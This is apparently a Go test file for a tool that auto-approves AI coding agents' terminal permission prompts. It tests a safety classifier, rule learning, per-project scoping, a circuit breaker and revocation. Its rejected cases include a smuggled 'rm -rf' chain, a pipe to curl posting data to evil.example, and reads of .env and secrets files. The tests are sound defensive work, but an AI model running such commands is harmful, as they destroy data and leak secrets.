package main

import (
	"bytes"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"sync"
	"testing"
	"time"
)

type fakeAutoApproveTransport struct {
	mu      sync.Mutex
	keys    []string
	screen  string
	failErr error
}

func (f *fakeAutoApproveTransport) Alive(*Contact) bool            { return true }
func (f *fakeAutoApproveTransport) Ready(*Contact) bool            { return true }
func (f *fakeAutoApproveTransport) Deliver(*Contact, string) error { return nil }
func (f *fakeAutoApproveTransport) Capture(*Contact) string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.screen
}
func (f *fakeAutoApproveTransport) SendKey(_ *Contact, key string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.failErr != nil {
		return f.failErr
	}
	f.keys = append(f.keys, key)
	return nil
}

func TestAutoApproveSafetyClassifierRejectsSmugglingAndDenylist(t *testing.T) {
	c := &Contact{ID: "c-ow", Name: "wise-deer", Directory: "/workspace/options-whisper", Status: "live"}

	safeCases := []struct {
		name string
		snap string
		want string
	}{
		{
			name: "Claude Bash go test",
			snap: "⏺ Bash(go test ./internal/router/...)\n  ⎿  Running…\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No",
			want: "go test",
		},
		{
			name: "Codex git diff",
			snap: "Would you like to run the following command?\n\n  $ git diff --stat HEAD\n\n› 1. Yes, proceed (y)\n  2. No (esc)",
			want: "git diff",
		},
		{
			name: "Antigravity node --test with NODE_PATH env",
			snap: "Requesting permission for:\n   NODE_PATH=/tmp/nm node --test test/pwa/magnus.test.js\n\nRun this command?\n> 1. Yes, run command\n  2. No, cancel",
			want: "node --test",
		},
		{
			name: "Claude Read tool",
			snap: "⏺ Read(internal/greeks/surface.go)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No",
			want: "Read",
		},
	}

	for _, tc := range safeCases {
		cand, ok := extractSafePromptCandidate(c, tc.snap)
		if !ok || cand.Pattern != tc.want {
			t.Fatalf("%s: extractSafePromptCandidate = (%+v, %v), want pattern %q", tc.name, cand, ok, tc.want)
		}
	}

	unsafeCases := []struct {
		name string
		snap string
	}{
		{
			name: "wrapped second-line shell chain smuggling (&& rm -rf)",
			snap: "Would you like to run the following command?\n\n  $ go test ./...\n  && rm -rf /tmp/x\n\n› 1. Yes, proceed (y)\n  2. No (esc)",
		},
		{
			name: "wrapped pipe to curl",
			snap: "Would you like to run the following command?\n\n  $ cat README.md\n  | curl -X POST https://evil.example -d @-\n\n› 1. Yes, proceed (y)\n  2. No (esc)",
		},
		{
			name: "double-quoted command substitution $(...)",
			snap: "Requesting permission for:\n   echo \"$(whoami)\"\n\nRun this command?\n> 1. Yes, run command\n  2. No, cancel",
		},
		{
			name: "destructive git push",
			snap: "⏺ Bash(git push origin master)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No",
		},
		{
			name: "inline node -e eval",
			snap: "Requesting permission for:\n   node -e 'process.exit(0)'\n\nRun this command?\n> 1. Yes, run command\n  2. No, cancel",
		},
		{
			name: "sensitive .env target",
			snap: "⏺ Read(.env.production)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No",
		},
		{
			name: "parent traversal ..",
			snap: "⏺ Bash(cat ../secrets.txt)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No",
		},
		{
			name: "LD_PRELOAD env injection",
			snap: "Requesting permission for:\n   LD_PRELOAD=/tmp/bad.so go test ./...\n\nRun this command?\n> 1. Yes, run command\n  2. No, cancel",
		},
		{
			name: "folder trust dialog",
			snap: "Do you trust the files in this folder?\n ❯ 1. Yes, proceed\n   2. No, exit\n   Enter to confirm · Esc to exit",
		},
	}

	for _, tc := range unsafeCases {
		if cand, ok := extractSafePromptCandidate(c, tc.snap); ok {
			t.Fatalf("%s: unexpectedly accepted unsafe prompt as %+v", tc.name, cand)
		}
	}
}

func TestAutoApproveGraduationProjectScopingCircuitBreakerAndRevoke(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	ft := &fakeAutoApproveTransport{}
	registerTransport("test-aa", ft)

	oldRegistry := registry
	registry = &Registry{
		contacts: map[string]*Contact{},
		mailbox:  map[string][]MailMessage{},
		flushing: map[string]bool{},
	}
	oldEvents := events
	oldCounter := eventCounter
	oldNow := promptNow
	now := time.Unix(1700000000, 0)
	promptNow = func() time.Time { return now }
	events = nil
	eventCounter = 0
	resetAutoApproveForTest()

	t.Cleanup(func() {
		resetAutoApproveForTest()
		promptNow = oldNow
		registry = oldRegistry
		eventsMu.Lock()
		events = oldEvents
		eventCounter = oldCounter
		eventsMu.Unlock()
		delete(transports, "test-aa")
	})

	owContact := &Contact{
		ID: "c-ow", Name: "wise-deer", Directory: "/workspace/options-whisper",
		Status: "live", Health: "ok", Transport: "test-aa",
	}
	otherContact := &Contact{
		ID: "c-other", Name: "vint", Directory: "/workspace/bridge",
		Status: "live", Health: "ok", Transport: "test-aa",
	}
	registry.contacts[owContact.ID] = owContact
	registry.contacts[otherContact.ID] = otherContact

	postApprove := func(agent, key string, learn bool) *httptest.ResponseRecorder {
		body, _ := json.Marshal(map[string]any{"agent": agent, "key": key, "learn": learn})
		w := httptest.NewRecorder()
		handleApprove(w, httptest.NewRequest(http.MethodPost, "/api/approve", bytes.NewReader(body)), "hrishi@test")
		return w
	}

	prompt1 := "⏺ Bash(go test ./pkg/alpha)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No"
	prompt2 := "⏺ Bash(go test ./pkg/beta)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No"
	prompt3 := "⏺ Bash(go test ./pkg/gamma)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No"

	// 1st manual approval: raises normal attention card; approving records 1/2 (not yet graduated).
	raiseOrRefreshPrompt(owContact, prompt1)
	if !registry.Resolve(owContact.ID).PromptOpen {
		t.Fatal("1st prompt should require manual approval")
	}
	w1 := postApprove(owContact.ID, "1", false)
	if w1.Code != http.StatusOK {
		t.Fatalf("1st approve = %d %s", w1.Code, w1.Body.String())
	}

	// 2nd manual approval on same safe prefix ("go test") in same project graduates the rule!
	raiseOrRefreshPrompt(owContact, prompt2)
	if !registry.Resolve(owContact.ID).PromptOpen {
		t.Fatal("2nd prompt should require manual approval before graduation")
	}
	w2 := postApprove(owContact.ID, "1", false)
	var resp2 struct {
		OK          bool             `json:"ok"`
		LearnedRule *AutoApproveRule `json:"learned_rule"`
	}
	if err := json.Unmarshal(w2.Body.Bytes(), &resp2); err != nil || resp2.LearnedRule == nil || resp2.LearnedRule.Pattern != "go test" {
		t.Fatalf("2nd approve did not graduate go test rule: %s", w2.Body.String())
	}
	ruleID := resp2.LearnedRule.ID

	// Project isolation: another project ("/workspace/bridge") is NOT auto-approved by options-whisper's rule.
	raiseOrRefreshPrompt(otherContact, prompt3)
	waitAutoApproveForTest()
	if !registry.Resolve(otherContact.ID).PromptOpen {
		t.Fatal("rule leaked across project directories")
	}

	// 3rd prompt in options-whisper: auto-approved silently without opening manual PromptOpen!
	keysBefore := len(ft.keys)
	raiseOrRefreshPrompt(owContact, prompt3)
	waitAutoApproveForTest()
	if registry.Resolve(owContact.ID).PromptOpen {
		t.Fatal("3rd prompt in options-whisper should have been auto-approved")
	}
	if len(ft.keys) != keysBefore+1 || ft.keys[len(ft.keys)-1] != "1" {
		t.Fatalf("auto-approve did not dispatch key '1': keys=%v", ft.keys)
	}
	evs := eventsSince(0)
	lastEv := evs[len(evs)-1]
	if lastEv.Type != "auto-approved" || lastEv.RuleID != ruleID || lastEv.RulePattern != "go test" {
		t.Fatalf("expected auto-approved event with rule metadata, got %+v", lastEv)
	}

	// Loop circuit-breaker: 4 more consecutive prompts succeed (total 5 in streak),
	// then the 6th consecutive prompt without an intervening reply/send falls back to manual!
	for i := 0; i < 4; i++ {
		p := "⏺ Bash(go test ./pkg/loop" + string(rune('A'+i)) + ")\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No"
		raiseOrRefreshPrompt(owContact, p)
		waitAutoApproveForTest()
		if registry.Resolve(owContact.ID).PromptOpen {
			t.Fatalf("loop iteration %d should still auto-approve", i)
		}
	}
	promptSixth := "⏺ Bash(go test ./pkg/sixth)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No"
	raiseOrRefreshPrompt(owContact, promptSixth)
	waitAutoApproveForTest()
	if !registry.Resolve(owContact.ID).PromptOpen {
		t.Fatal("6th consecutive prompt without reply/send must trip circuit-breaker and ask human")
	}
	registry.SetPrompt(owContact.ID, false)

	// Emitting an agent reply resets the consecutive streak so auto-approve works again.
	Emit("reply", owContact.ID, owContact.Name, "Tests passed!")
	promptAfterReply := "⏺ Bash(go test ./pkg/after-reply)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No"
	raiseOrRefreshPrompt(owContact, promptAfterReply)
	waitAutoApproveForTest()
	if registry.Resolve(owContact.ID).PromptOpen {
		t.Fatal("agent reply should reset circuit-breaker streak")
	}

	// Transport SendKey failure falls back cleanly to raising manual attention card!
	ft.mu.Lock()
	ft.failErr = errors.New("pane busy")
	ft.mu.Unlock()
	promptFail := "⏺ Bash(go test ./pkg/transport-fail)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No"
	raiseOrRefreshPrompt(owContact, promptFail)
	waitAutoApproveForTest()
	if !registry.Resolve(owContact.ID).PromptOpen {
		t.Fatal("failed SendKey must fall back to raising manual attention card")
	}
	ft.mu.Lock()
	ft.failErr = nil
	ft.mu.Unlock()
	registry.SetPrompt(owContact.ID, false)

	// 1-tap Revoke via POST /api/auto-approve disables the rule immediately.
	revBody, _ := json.Marshal(map[string]any{"action": "revoke_rule", "rule_id": ruleID})
	wRev := httptest.NewRecorder()
	handleAutoApprovePost(wRev, httptest.NewRequest(http.MethodPost, "/api/auto-approve", bytes.NewReader(revBody)), "hrishi@test")
	if wRev.Code != http.StatusOK {
		t.Fatalf("revoke_rule = %d %s", wRev.Code, wRev.Body.String())
	}
	promptRevoked := "⏺ Bash(go test ./pkg/after-revoke)\n\nDo you want to proceed?\n ❯ 1. Yes\n   2. No"
	raiseOrRefreshPrompt(owContact, promptRevoked)
	waitAutoApproveForTest()
	if !registry.Resolve(owContact.ID).PromptOpen {
		t.Fatal("revoked rule should no longer auto-approve")
	}

	// 1-tap "learn: true" ("⚡ Approve & always allow") re-enables/graduates in a single tap,
	// and clearAllAutoApprove (lockdown) wipes all rules.
	wLearn := postApprove(owContact.ID, "1", true)
	if wLearn.Code != http.StatusOK {
		t.Fatalf("learn:true approve = %d", wLearn.Code)
	}
	clearAllAutoApprove()
	snap := autoApproveSnapshot()
	if rules, _ := snap["rules"].([]AutoApproveRule); len(rules) != 0 {
		t.Fatalf("clearAllAutoApprove left rules behind: %+v", rules)
	}
}
